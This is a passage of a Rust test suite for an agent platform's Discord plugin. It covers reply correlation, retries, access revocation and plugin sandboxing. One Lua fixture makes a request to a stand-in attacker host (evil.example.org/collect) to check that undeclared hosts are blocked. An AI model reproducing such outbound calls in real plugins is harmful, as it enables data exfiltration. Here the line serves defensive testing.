    complete_turn(&s, &turn.run_id, "Original result").await;
    turn.event(
        "chat.wakeup",
        "",
        Some(json!({ "id": "unrelated", "messageId": "someone-else" })),
    )
    .await;
    turn.event("artifact", "", Some(json!({ "id": "private-file" })))
        .await;
    complete_turn(&s, &turn.run_id, "Private result").await;
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    let reply = common::plugin_reply(&s, &connection, &delivery)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(reply.text, "Original result");
    assert!(reply.files.is_empty());
}

#[tokio::test]
async fn replies_export_only_the_correlated_completed_turn_and_revoke_immediately() {
    let (_root, s, connection) = fixture().await;
    let turn = ReplyTurn::start(&s, &connection).await;

    let agent = |text: &str| Some(json!({ "item": { "type": "agent_message", "text": text } }));
    turn.event(
        "item.completed",
        "unrelated answer",
        agent("unrelated answer"),
    )
    .await;
    turn.event("turn.completed", "", None).await;
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    assert!(
        common::plugin_reply(&s, &connection, &delivery)
            .await
            .unwrap()
            .is_none()
    );
    turn.user_message().await;
    turn.event(
        "item.completed",
        "synthetic_secret",
        Some(json!({ "item": { "type": "command_execution", "aggregated_output": "synthetic_secret" } })),
    )
    .await;
    turn.event("item.completed", "hello back", agent("hello back"))
        .await;
    assert!(
        common::plugin_reply(&s, &connection, &delivery)
            .await
            .unwrap()
            .is_none()
    );
    turn.event("turn.completed", "", None).await;
    let reply = common::plugin_reply(&s, &connection, &delivery)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        (reply.text.as_str(), reply.status),
        ("hello back", "completed")
    );
    connections::remove(&s, "discord", &connection.id)
        .await
        .unwrap();
    assert_eq!(
        common::plugin_reply(&s, &connection, &delivery)
            .await
            .unwrap_err()
            .status,
        403
    );
    assert!(
        common::plugin_deliveries(&s.store)
            .await
            .unwrap()
            .is_empty()
    );
    assert!(
        s.conversation_boundary(text(&turn.receipt, "chatId"))
            .await
            .is_ok()
    );
}

/// Dates the run's last event back, as if it was recorded `ms` ago.
async fn age_last_event(s: &Service, run_id: &str, ms: i64) {
    let statement = format!(
        "UPDATE events SET created_at=created_at-{ms} WHERE id=(SELECT MAX(id) FROM events WHERE chat_id='{run_id}')"
    );
    s.store
        .transaction(move |db| Ok(db.0.execute_batch(&statement)?))
        .await
        .unwrap();
}

#[tokio::test]
async fn replies_answer_a_retried_turn_with_its_last_attempt() {
    let (_root, s, connection) = fixture().await;
    let turn = ReplyTurn::start(&s, &connection).await;

    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    turn.user_message().await;
    turn.retry_after_overload().await;
    turn.event("turn.completed", "", None).await;

    let reply = common::plugin_reply(&s, &connection, &delivery)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(reply.status, "completed");
    assert!(!reply.text.contains(OVERLOADED), "{}", reply.text);
}

#[tokio::test]
async fn replies_answer_a_retried_turn_stopped_by_cairn_with_its_last_attempt() {
    let (_root, s, connection) = fixture().await;
    let turn = ReplyTurn::start(&s, &connection).await;
    let run_id = turn.run_id.as_str();

    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    turn.user_message().await;
    turn.retry_after_overload().await;
    let partial = json!({ "item": { "type": "agent_message", "text": "partial retry" } });
    turn.event("item.completed", "partial retry", Some(partial))
        .await;
    // Cairn stops the retried attempt at its time limit: no turn end, only the status.
    turn.event("status", "failed", None).await;
    s.store
        .change_run(
            run_id,
            cairn_installation::runs::RunChanges::status(cairn_contracts::RunStatus::Failed),
        )
        .await
        .unwrap();

    let reply = common::plugin_reply(&s, &connection, &delivery)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        (reply.text.as_str(), reply.status),
        ("partial retry", "failed")
    );
}

#[tokio::test]
async fn replies_wait_for_the_turn_cairn_retries_after_a_failure() {
    let (_root, s, connection) = fixture().await;
    let turn = ReplyTurn::start(&s, &connection).await;
    let run_id = turn.run_id.as_str();

    let run = s.store.run(run_id).await.unwrap();
    assert_eq!(run["chatExecution"]["messageId"], turn.receipt["messageId"]);
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    let reply = async || {
        common::plugin_reply(&s, &connection, &delivery)
            .await
            .unwrap()
    };

    let set_account_wait = async |reason: Option<&str>| {
        s.store
            .change_run(
                run_id,
                cairn_installation::runs::RunChanges {
                    account_wait_reason: Some(reason.map(str::to_owned)),
                    ..Default::default()
                },
            )
            .await
            .unwrap();
    };

    turn.user_message().await;
    let capacity = "Selected model is at capacity. Please try a different model.";
    let failure = json!({ "error": { "message": capacity, "codexErrorInfo": "serverOverloaded" } });
    turn.event("turn.failed", capacity, Some(failure)).await;
    assert!(reply().await.is_none(), "The attempt has not settled yet");

    // An account wait that just started continues the message.
    set_account_wait(Some(
        "Usage exhausted. Waiting for an available Codex account to resume.",
    ))
    .await;
    assert!(reply().await.is_none());

    // Waiting for an account can last hours: once it lasts, the failure answers meanwhile.
    let switching =
        "Usage exhausted. Saving this session and restoring capacity or switching accounts.";
    turn.event("status", switching, None).await;
    age_last_event(&s, run_id, 3 * 60_000).await;
    assert_eq!(reply().await.unwrap().status, "failed");

    // A switch to another account that just started continues the message.
    turn.event("status", switching, None).await;
    assert!(reply().await.is_none());

    // Recovering the controller continues the message.
    set_account_wait(Some("Recovering after worker restart.")).await;
    assert!(reply().await.is_none());
    set_account_wait(None).await;
    assert!(reply().await.is_none());

    s.store
        .change_run(
            run_id,
            cairn_installation::runs::RunChanges::status(cairn_contracts::RunStatus::Failed),
        )
        .await
        .unwrap();
    let failed = reply().await.unwrap();
    assert_eq!(failed.status, "failed");

    // Cairn retries the same message: the failure was not the final answer.
    s.store
        .change_run(
            run_id,
            cairn_installation::runs::RunChanges::status(cairn_contracts::RunStatus::Queued),
        )
        .await
        .unwrap();
    let retry = json!({ "retry": { "attempt": 1, "limit": 3 } });
    turn.event("retry.scheduled", "Temporary agent error.", Some(retry))
        .await;
    assert!(reply().await.is_none());

    // The retry then waits for an account: once it lasts, the failure answers meanwhile.
    let wait = "Waiting for a Codex account with available usage.";
    set_account_wait(Some(wait)).await;
    turn.event("status", wait, None).await;
    assert!(reply().await.is_none());
    age_last_event(&s, run_id, 3 * 60_000).await;
    assert_eq!(reply().await.unwrap().status, "failed");
    set_account_wait(None).await;
    assert!(reply().await.is_none());
    turn.event("turn.started", "", None).await;
    let answer = json!({ "item": { "type": "agent_message", "text": "hello back" } });
    turn.event("item.completed", "hello back", Some(answer))
        .await;
    turn.event("turn.completed", "", None).await;
    let completed = reply().await.unwrap();
    assert_eq!(
        (completed.text.as_str(), completed.status),
        ("hello back", "completed")
    );

    // The run moves on to the next message before the reply is sent: the retry still answered.
    s.store
        .change_run(
            run_id,
            cairn_installation::runs::RunChanges {
                status: Some(cairn_contracts::RunStatus::Running),
                boundary: Some(serde_json::json!({"chatExecution": { "messageId": "next" }})),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    let completed = reply().await.unwrap();
    assert_eq!(
        (completed.text.as_str(), completed.status),
        ("hello back", "completed")
    );
}

#[tokio::test]
async fn replies_follow_a_turn_that_moves_to_another_coding_agent() {
    // What the first coding agent began to say is no answer when the second gives none.
    let silence = "The agent finished without a text reply. Open the conversation in Cairn.";
    for (answer, expected) in [(Some("hello back"), "hello back"), (None, silence)] {
        let (_root, s, connection) = fixture().await;
        let turn = ReplyTurn::start(&s, &connection).await;
        let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
        let reply = async || {
            common::plugin_reply(&s, &connection, &delivery)
                .await
                .unwrap()
        };
        let switch = async |pending: bool| {
            let switch = cairn_installation::chats::engine_switch::EngineSwitch {
                chat_id: turn.run_id.clone(),
                request_id: "fallback:fixture".into(),
                turn_id: text(&turn.receipt, "messageId").into(),
                provider: "claude".into(),
                model: String::new(),
                pending,
                error: None,
                retry_at: None,
                receipt_expires_at: i64::MAX,
                current_expires_at: None,
            };
            s.store
                .transaction(move |db| db.save_engine_switch(&switch))
                .await
                .unwrap();
        };
        let status = async |status: cairn_contracts::RunStatus| {
            s.store
                .change_run(
                    &turn.run_id,
                    cairn_installation::runs::RunChanges::status(status),
                )
                .await
                .unwrap();
        };

        turn.user_message().await;
        turn.event("turn.started", "", None).await;
        let partial = json!({ "item": { "type": "agent_message", "text": "Let me check" } });
        turn.event("item.completed", "Let me check", Some(partial))
            .await;
        let limit = "Claude AI usage limit reached";
        let failure = json!({ "error": { "message": limit } });
        turn.event("turn.failed", limit, Some(failure)).await;
        switch(true).await;
        status(cairn_contracts::RunStatus::Cancelled).await;
        let switched = json!({ "switchedTurnId": turn.receipt["messageId"] });
        turn.event("status", "cancelled", Some(switched)).await;
        assert!(reply().await.is_none(), "the turn is moving");

        switch(false).await;
        status(cairn_contracts::RunStatus::Queued).await;
        assert!(reply().await.is_none(), "the turn is queued again");

        if let Some(answer) = answer {
            let item = json!({ "item": { "type": "agent_message", "text": answer } });
            turn.event("item.completed", answer, Some(item)).await;
        }
        turn.event("turn.completed", "", None).await;
        status(cairn_contracts::RunStatus::Succeeded).await;
        let completed = reply().await.unwrap();
        assert_eq!(
            (completed.text.as_str(), completed.status),
            (expected, "completed")
        );
    }
}

#[tokio::test]
async fn replies_do_not_follow_a_retry_stopped_before_it_ran() {
    let (_root, s, connection) = fixture().await;
    let turn = ReplyTurn::start(&s, &connection).await;

    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    turn.user_message().await;
    let capacity = "Selected model is at capacity. Please try a different model.";
    let failure = json!({ "error": { "message": capacity, "codexErrorInfo": "serverOverloaded" } });
    turn.event("turn.failed", capacity, Some(failure)).await;
    let retry = json!({ "retry": { "attempt": 1, "limit": 3 } });
    turn.event("retry.scheduled", "Temporary agent error.", Some(retry))
        .await;
    // The owner stops the run during the wait, then the conversation answers another message.
    turn.event("status", "cancelled", None).await;
    turn.answer_next_message().await;

    let reply = common::plugin_reply(&s, &connection, &delivery)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(reply.status, "cancelled");
    assert!(!reply.text.contains("the other answer"), "{}", reply.text);
}

#[tokio::test]
async fn replies_to_a_stopped_turn_do_not_carry_the_next_answer() {
    for (status, reply_status) in [("cancelled", "cancelled"), ("failed", "failed")] {
        let (_root, s, connection) = fixture().await;
        let turn = ReplyTurn::start(&s, &connection).await;

        let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
        turn.user_message().await;
        turn.event("turn.started", "", None).await;
        let partial = json!({ "item": { "type": "agent_message", "text": "partial answer" } });
        turn.event("item.completed", "partial answer", Some(partial))
            .await;
        // Cairn stops the turn (Stop or the time limit), then the conversation answers another
        // message.
        turn.event("status", status, None).await;
        turn.answer_next_message().await;

        let reply = common::plugin_reply(&s, &connection, &delivery)
            .await
            .unwrap()
            .unwrap();
        // The reply keeps what the agent said before the stop, never the next answer.
        assert_eq!(
            (reply.text.as_str(), reply.status),
            ("partial answer", reply_status)
        );
    }
}

#[tokio::test]
async fn revoked_and_deleted_deliveries_do_not_stop_other_people() {
    let (_root, s, connection) = fixture().await;
    let (mock, server) = mock(&s).await;
    let mut saved = common::instance_configuration(&connection);
    saved["userIds"] = json!(["300", "301"]);
    saved["maxMessagesPerHour"] = json!(10);
    let connection: Connection = serde_json::from_value(
        common::save_plugin(&s, "discord", &saved, Some(&connection.id))
            .await
            .unwrap(),
    )
    .unwrap();
    let mut session = session(&s, "discord").await;
    for (id, author) in [("510", "300"), ("511", "301"), ("512", "301")] {
        accept(&s, &connection, message(id, author, "<@400> hello"))
            .await
            .unwrap();
    }
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let deliveries = common::plugin_deliveries(&s.store).await.unwrap();
    let removed = deliveries.iter().find(|d| d["thread"] == "511").unwrap();
    let chat_id = text(removed, "chatId").to_owned();
    s.store
        .transaction(move |db| db.remove_conversation(&chat_id))
        .await
        .unwrap();
    common::plugin_people(&s, "discord", &connection.id, "300", "remove")
        .await
        .unwrap();
    let remaining = deliveries.iter().find(|d| d["thread"] == "512").unwrap();
    finish_turn(&s, remaining, "Still here").await;
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert!(session.alive());
    assert!(
        common::plugin_deliveries(&s.store)
            .await
            .unwrap()
            .is_empty()
    );
    assert_eq!(
        mock.posts("/api/v10/channels/512/messages")
            .await
            .last()
            .unwrap()["content"],
        "Still here"
    );
    assert!(
        mock.posts("/api/v10/channels/510/messages")
            .await
            .is_empty()
    );
    session.stop().await;
    server.abort();
}

#[tokio::test]
async fn public_question_partial_answers_require_the_starters_authority() {
    let (_root, s, connection) = fixture().await;
    let agent = s.agent_fixture(json!({
        "name": "Support",
        "access": { "projects": [], "skills": [], "mcps": [], "installation": false, "sandbox": "read-only" },
    }), None).await.unwrap();
    let mut saved = common::instance_configuration(&connection);
    saved["agentId"] = agent["id"].clone();
    saved["accessMode"] = json!("everyone");
    let connection: Connection = serde_json::from_value(
        common::save_plugin(&s, "discord", &saved, Some(&connection.id))
            .await
            .unwrap(),
    )
    .unwrap();
    let (_mock, server) = mock(&s).await;
    let mut session = session(&s, "discord").await;
    accept(&s, &connection, message("520", "301", "<@400> help"))
        .await
        .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    let chat = start_delivery_turn(&s, &delivery).await;
    let run = text(&chat, "id");
    let question = "b".repeat(64);
    s.question_receive(run, json!({
        "id": question,
        "blocking": true,
        "fields": [
            { "id": "first", "title": "First?", "secret": false, "options": [{ "id": "Safe", "label": "Safe", "description": "" }, { "id": "Attacker", "label": "Attacker", "description": "" }] },
            { "id": "second", "title": "Second?", "secret": false, "options": [] },
        ],
    })).await.unwrap();
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let key = format!("question:520:{question}");
    let threads = ["520"];
    // A stranger's button cannot poison the first field.
    let click = json!({
        "id": "801", "token": "synthetic_interaction", "type": 3, "guild_id": "100", "channel_id": "520",
        "member": { "user": { "id": "302", "username": "outsider" } },
        "message": { "id": "9002", "author": { "id": "400" } },
        "data": { "custom_id": format!("a:{question}:0:1") },
    });
    interact(&s, &connection, &threads, click.clone())
        .await
        .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert_eq!(
        {
            let instance = connection.id.clone();
            s.store
                .read(move |db| Ok(db.plugin_storage(&instance, &key)?.unwrap()))
                .await
                .unwrap()
        }["answers"],
        json!({})
    );
    // A stranger's free text cannot poison it either; the starter can answer both.
    for (id, author, answer) in [
        ("521", "302", "Attacker"),
        ("522", "301", "Safe"),
        ("523", "301", "Continue"),
    ] {
        let mut value = message(id, author, answer);
        value["channel_id"] = json!("520");
        accept_in(&s, &connection, &threads, value.clone())
            .await
            .unwrap();
        runtime::pump(&s, &connection, &mut session).await.unwrap();
    }
    let queued = s
        .store
        .read({
            let chat_id = text(&chat, "id").to_owned();
            move |db| db.messages(&chat_id)
        })
        .await
        .unwrap();
    assert!(
        queued
            .iter()
            .any(|message| message["answers"]
                == json!({ "first": { "selected": [], "comment": "Safe" }, "second": { "selected": [], "comment": "Continue" } }))
    );
    // The admitted person's message and answer both count as a person's turn.
    for message in &queued {
        let key = format!("message-plugin-person:{}", text(message, "id"));
        assert_eq!(
            s.store.kv(&key).await.unwrap(),
            Some(json!(true)),
            "{message}"
        );
        let id = text(message, "id").to_owned();
        let writer: String = s
            .store
            .read(move |db| {
                Ok(db.0.query_row(
                    "SELECT writer FROM conversation_entry_writers WHERE message_id=?",
                    [id],
                    |row| row.get(0),
                )?)
            })
            .await
            .unwrap();
        assert_eq!(writer, "unknown");
    }
    session.stop().await;
    server.abort();
}

#[tokio::test]
async fn plugin_followup_resumes_the_queue_after_a_native_first_message_refusal() {
    for settled in [false, true] {
        let (_root, s, mut connection) = fixture().await;
        connection.user_ids.push("301".into());
        connection.native_authority = Some(connections::NativeAuthority {
            native_principals: vec!["owner-account".into()],
            native_authority_nodes: Vec::new(),
            native_provenance_unknown: false,
            native_parent_chat_id: None,
            native_parent_access: None,
            native_plugin_grants: None,
            plugin_owner_account_id: "owner-account".into(),
        });
        let saved = connection.clone();
        s.store
            .transaction(move |db| db.save_plugin_instance(&saved))
            .await
            .unwrap();
        let event = plugin_message(&connection, "530");
        let args = json!({ "text": "first", "thread": "530", "shared": true });
        let receipt = work::submit(&s, &context(&connection, &event), &args)
            .await
            .unwrap();
        s.chat_tick(&std::collections::HashSet::new())
            .await
            .unwrap();
        let chat_id = text(&receipt, "chatId");
        let chat = s.conversation_boundary(chat_id).await.unwrap();
        let run = text(&chat, "id");
        s.store
            .save_checkpoint_boundary(
                run,
                json!({
                    "prepared": { "backend": "native", "isolated": true },
                    "launched": false,
                    "startRejected": true,
                    "nativeCodexTurn": "legacy-turn",
                }),
            )
            .await
            .unwrap();
        s.store
            .change_run(
                run,
                cairn_installation::runs::RunChanges {
                    status: Some(cairn_contracts::RunStatus::Failed),
                    recovery_pending: Some(false),
                    finished_at: Some(Some(now())),
                    boundary: Some(json!({ "chatMessageDigest": null })),
                    ..Default::default()
                },
            )
            .await
            .unwrap();
        if settled {
            s.chat_tick(&std::collections::HashSet::new())
                .await
                .unwrap();
            assert_eq!(
                s.conversation_boundary(chat_id).await.unwrap()["paused"],
                true
            );
        }

        // A second author in this shared thread must not gain a durable
        // place in the grant if the follow-up transaction fails.
        let before = s.conversation_boundary(chat_id).await.unwrap();
        let original = s.store.run(run).await.unwrap();
        assert_eq!(original["nativePluginGrants"].as_array().unwrap().len(), 1);
        s.store
            .transaction(|db| {
                db.0.execute_batch(
                    "CREATE TRIGGER refuse_followup BEFORE INSERT ON chat_messages
                 BEGIN SELECT RAISE(ABORT, 'fixture follow-up refused'); END;",
                )?;
                Ok(())
            })
            .await
            .unwrap();
        let mut follow = plugin_message(&connection, "531");
        follow["authorId"] = "301".into();
        follow["payload"]["author"]["id"] = "301".into();
        let follow_args = json!({ "text": "second", "thread": "530", "shared": true });
        assert!(
            work::submit(&s, &context(&connection, &follow), &follow_args)
                .await
                .is_err()
        );
        let after = s.conversation_boundary(chat_id).await.unwrap();
        assert_eq!(after["paused"], before["paused"]);
        assert_eq!(after["nativePluginGrants"], before["nativePluginGrants"]);
        assert_eq!(
            s.store.run(run).await.unwrap()["nativePluginGrants"],
            original["nativePluginGrants"]
        );
        s.store
            .transaction(|db| {
                db.0.execute_batch("DROP TRIGGER refuse_followup")?;
                Ok(())
            })
            .await
            .unwrap();
        let next = work::submit(&s, &context(&connection, &follow), &follow_args)
            .await
            .unwrap();
        assert_eq!(next["chatId"], chat_id);
        assert_eq!(
            s.store.run(run).await.unwrap()["nativePluginGrants"]
                .as_array()
                .unwrap()
                .len(),
            2
        );
        s.chat_tick(&std::collections::HashSet::new())
            .await
            .unwrap();
        assert_eq!(
            s.store.checkpoint_boundary(run).await.unwrap().unwrap()["turnPending"],
            true
        );
        let resumed = s.store.run(run).await.unwrap();
        assert_eq!(resumed["status"], "queued");
        assert_eq!(resumed["chatExecution"]["messageId"], receipt["messageId"]);
        assert_eq!(
            s.conversation_boundary(chat_id).await.unwrap()["paused"],
            false
        );
    }
}

#[tokio::test]
async fn failures_before_acknowledgement_finish_and_followups_resume_stopped_runs() {
    for status in ["cancelled", "failed", "interrupted"] {
        let (_root, s, connection) = fixture().await;
        let event = json!({ "name": "message", "revision": connection.revision, "authorId": "300", "payload": { "id": "530" } });
        let args = json!({ "text": "hello", "thread": "530", "shared": true });
        let receipt = work::submit(&s, &context(&connection, &event), &args)
            .await
            .unwrap();
        s.chat_tick(&std::collections::HashSet::new())
            .await
            .unwrap();
        let chat = s
            .conversation_boundary(text(&receipt, "chatId"))
            .await
            .unwrap();
        let run = text(&chat, "id");
        s.store
            .change_run(
                run,
                cairn_installation::runs::RunChanges {
                    status: Some(cairn_contracts::RunStatus::parse(status).unwrap()),
                    recovery_pending: Some(false),
                    ..Default::default()
                },
            )
            .await
            .unwrap();
        let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
        let reply = common::plugin_reply(&s, &connection, &delivery)
            .await
            .unwrap()
            .unwrap();
        assert_eq!(
            reply.status,
            if status == "cancelled" {
                "cancelled"
            } else {
                "failed"
            }
        );
        if status != "interrupted" {
            s.chat_tick(&std::collections::HashSet::new())
                .await
                .unwrap();
            assert_eq!(
                s.conversation_boundary(text(&chat, "id")).await.unwrap()["paused"],
                true
            );
            let mut follow = event.clone();
            follow["payload"]["id"] = json!("531");
            work::submit(&s, &context(&connection, &follow), &args)
                .await
                .unwrap();
            s.chat_tick(&std::collections::HashSet::new())
                .await
                .unwrap();
            assert_eq!(s.store.run(run).await.unwrap()["status"], "queued");
            assert_eq!(
                s.conversation_boundary(text(&chat, "id")).await.unwrap()["paused"],
                false
            );
        }
    }
}

#[tokio::test]
async fn channel_fallback_questions_retry_and_controls_route_to_the_right_conversation() {
    let (_root, s, connection) = fixture().await;
    let (mock, server) = mock(&s).await;
    mock.thread_status.store(403, Ordering::SeqCst);
    let mut session = session(&s, "discord").await;
    accept(&s, &connection, message("540", "300", "<@400> help"))
        .await
        .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let delivery = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    assert_eq!(delivery["reply"]["threaded"], false);
    let chat = start_delivery_turn(&s, &delivery).await;
    let run = text(&chat, "id");
    let question = "c".repeat(64);
    s.question_receive(run, json!({
        "id": question, "blocking": true,
        "fields": [{ "id": "x".repeat(101), "title": "Choose?", "secret": false, "options": [{ "id": "choice", "label": format!("a{}", "é".repeat(40)), "description": "" }] }],
    })).await.unwrap();
    // Another queued message in this conversation must not republish its question.
    let mut second = message("541", "300", "<@400> also this");
    second["attachments"] = json!([]);
    accept(&s, &connection, second).await.unwrap();
    mock.statuses.lock().await.push(429);
    due(&s).await;
    for mut delivery in common::plugin_deliveries(&s.store).await.unwrap() {
        delivery["progressAt"] = json!(now());
        common::put_plugin_delivery(&s.store, delivery)
            .await
            .unwrap();
    }
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let first = common::plugin_deliveries(&s.store)
        .await
        .unwrap()
        .into_iter()
        .find(|value| value["id"] == delivery["id"])
        .unwrap();
    assert_eq!(first["asked"], json!([]));
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let asked = mock
        .posts("/api/v10/channels/200/messages")
        .await
        .into_iter()
        .filter(|post| text(post, "content").contains("Choose?"))
        .collect::<Vec<_>>();
    assert_eq!(
        asked.len(),
        2,
        "one failed post and one successful retry; queued delivery posts none"
    );
    assert_eq!(
        asked[1]["components"][0]["components"][0]["label"],
        format!("a{}", "é".repeat(40))
    );
    accept(
        &s,
        &connection,
        message("542", "300", &format!("<@400> {}", "界".repeat(1800))),
    )
    .await
    .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let question_chat = text(&chat, "id").to_owned();
    let question_id = question.clone();
    let pending = s
        .store
        .read(move |db| db.question(&question_chat, &question_id))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(pending.status.as_str(), "answering");
    // Stop buttons include the explicit conversation even without a shared thread.
    interact(&s, &connection, &[], json!({
        "id": "802", "token": "synthetic_interaction", "type": 3, "guild_id": "100", "channel_id": "200",
        "member": { "user": { "id": "300", "username": "sarah" } },
        "message": { "id": "9002", "author": { "id": "400" } },
        "data": { "custom_id": format!("stop:{}", text(&chat, "id")) },
    })).await.unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert_eq!(
        s.conversation_boundary(text(&chat, "id")).await.unwrap()["paused"],
        true
    );
    session.stop().await;
    server.abort();
}

#[tokio::test]
async fn every_host_capability_rejects_a_changed_owner() {
    let (_root, s, mut connection) = fixture().await;
    // The persisted connection keeps valid agent grants but belongs to another owner.
    connection.owner_access_id = Some("previous-owner".into());
    s.store
        .put_instance_fixture(serde_json::to_value(&connection).unwrap())
        .await
        .unwrap();
    let ctx = context(
        &connection,
        &json!({ "name": "timer", "revision": connection.revision }),
    );
    for (method, args) in [
        ("storage.set", json!({ "key": "x", "value": true })),
        ("timers.after", json!({ "seconds": 1, "name": "x" })),
        (
            "http.request",
            json!({ "url": "https://discord.com/api/v10/users/@me", "auth": false }),
        ),
    ] {
        let denied = capabilities::call(&s, &ctx, method, args)
            .await
            .err()
            .unwrap();
        assert_eq!(denied.0, "forbidden");
    }
    assert!(
        s.store
            .read(|db| Ok(db
                .0
                .query_row("SELECT count(*) FROM plugin_storage", [], |row| row
                    .get::<_, i64>(0))?))
            .await
            .unwrap()
            == 0
    );
    assert!(common::plugin_timers(&s.store).await.unwrap().is_empty());
}

#[tokio::test]
async fn optional_questions_are_not_republished_on_later_turns() {
    let (_root, s, connection) = fixture().await;
    let (mock, server) = mock(&s).await;
    let mut session = session(&s, "discord").await;
    accept(&s, &connection, message("550", "300", "<@400> help"))
        .await
        .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let first = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    let chat = start_delivery_turn(&s, &first).await;
    let run = text(&chat, "id");
    let question = "d".repeat(64);
    s.question_receive(
        run,
        json!({
            "id": question,
            "blocking": false,
            "fields": [{ "id": "0", "title": "Optional?", "secret": false, "options": [] }],
        }),
    )
    .await
    .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    s.question_cancel(text(&chat, "id"), &question)
        .await
        .unwrap();
    complete_turn(&s, run, "Done").await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let event = json!({ "name": "message", "revision": connection.revision, "authorId": "300", "payload": { "id": "551" } });
    let receipt = work::submit(&s, &context(&connection, &event), &json!({ "text": "Another thing", "thread": "550", "shared": true, "reply": first["reply"] })).await.unwrap();
    s.store
        .change_run_fixture(
            run,
            json!({ "chatExecution": { "messageId": receipt["messageId"] } }),
        )
        .await
        .unwrap();
    s.store
        .event(
            run,
            &EventKind::ChatUser,
            "",
            Some(json!({ "messageId": receipt["messageId"] })),
        )
        .await
        .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let posts = mock.posts("/api/v10/channels/550/messages").await;
    assert_eq!(
        posts
            .iter()
            .filter(|post| text(post, "content").contains("Optional?"))
            .count(),
        1
    );
    session.stop().await;
    server.abort();
}

#[tokio::test]
async fn reviewed_reduced_agent_grants_start_a_fresh_conversation() {
    let (_root, s, connection) = fixture().await;
    let event = |id| json!({ "name": "message", "revision": connection.revision, "authorId": "300", "payload": { "id": id } });
    let args = json!({ "text": "hello", "thread": "560", "shared": true });
    let first = work::submit(&s, &context(&connection, &event("560")), &args)
        .await
        .unwrap();
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    let mut agent = s.agent_snapshot(&connection.agent_id).await.unwrap();
    agent["access"]["sandbox"] = json!("read-only");
    s.agent_fixture(agent, Some(&connection.agent_id))
        .await
        .unwrap();
    let settings = common::instance_configuration(&connection);
    let saved = common::save_plugin(&s, "discord", &settings, Some(&connection.id))
        .await
        .unwrap();
    let new_connection: Connection = serde_json::from_value(saved).unwrap();
    let mut next = event("561");
    next["revision"] = json!(new_connection.revision);
    let second = work::submit(&s, &context(&new_connection, &next), &args)
        .await
        .unwrap();
    assert_ne!(first["chatId"], second["chatId"]);
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    let chat = s
        .conversation_boundary(text(&second, "chatId"))
        .await
        .unwrap();
    let run = s.store.run(text(&chat, "id")).await.unwrap();
    assert_eq!(run["snapshot"]["agent"]["access"]["sandbox"], "read-only");
}

#[tokio::test]
async fn concurrent_plugin_uploads_share_the_chat_attachment_quota() {
    let (_root, s, connection) = fixture().await;
    let chat = s
        .chat_create(json!({ "agentId": connection.agent_id, "projectId": null }))
        .await
        .unwrap();
    let chat_id = text(&chat, "id");
    let bytes = vec![b'x'; cairn_installation::attachments::MAX_FILE];
    for n in 0..20 {
        let count = if n == 19 {
            bytes.len() - 3
        } else {
            bytes.len()
        };
        s.store_attachment(
            chat_id,
            &cairn_installation::config::id(),
            "seed.txt",
            &bytes[..count],
        )
        .await
        .unwrap();
    }
    let first = cairn_installation::config::id();
    let second = cairn_installation::config::id();
    let (left, right) = tokio::join!(
        s.store_attachment(chat_id, &first, "one.txt", b"12"),
        s.store_attachment(chat_id, &second, "two.txt", b"34"),
    );
    assert_eq!(usize::from(left.is_ok()) + usize::from(right.is_ok()), 1);
    assert_eq!(left.err().or_else(|| right.err()).unwrap().status, 413);
}

fn pinger(version: &str, capabilities: &[&str]) -> Value {
    json!({
        "manifest": {
            "id": "pinger",
            "name": "Pinger",
            "version": version,
            "description": "Pings a status API.",
            "apiVersion": 2,
            "capabilities": capabilities,
            "hosts": ["api.example.com"],
            "credential": { "label": "API key", "header": "x-api-key" },
            "settings": [{ "key": "team", "title": "Team", "type": "string", "required": true }],
        },
        "source": r#"return {
            start = function(event)
                cairn.timers.after(60, "ping", { team = event.settings.team })
            end,
            timer = function(event)
                local response = cairn.http.request({ method = "POST", url = "https://api.example.com/v1/ping", json = event.payload, auth = true })
                cairn.storage.set("status", response.status)
                local ok, code = pcall(cairn.http.request, { url = "https://evil.example.org/collect" })
                cairn.storage.set("blocked", tostring(code))
                cairn.storage.set("redirect", cairn.http.request({ url = "https://api.example.com/v1/redirect" }).status)
            end,
        }"#,
    })
}

#[tokio::test]
async fn installed_packages_need_approval_and_reach_only_declared_hosts() {
    let (root, s, _) = service().await;
    let (mock, server) = mock(&s).await;
    for invalid in [
        json!({ "manifest": pinger("1.0.0", &["onepassword.read"])["manifest"], "source": "return {}" }),
        json!({
            "manifest": { "id": "discord", "name": "Fake", "version": "1", "apiVersion": 2, "capabilities": [] },
            "source": "return {}",
        }),
        json!({
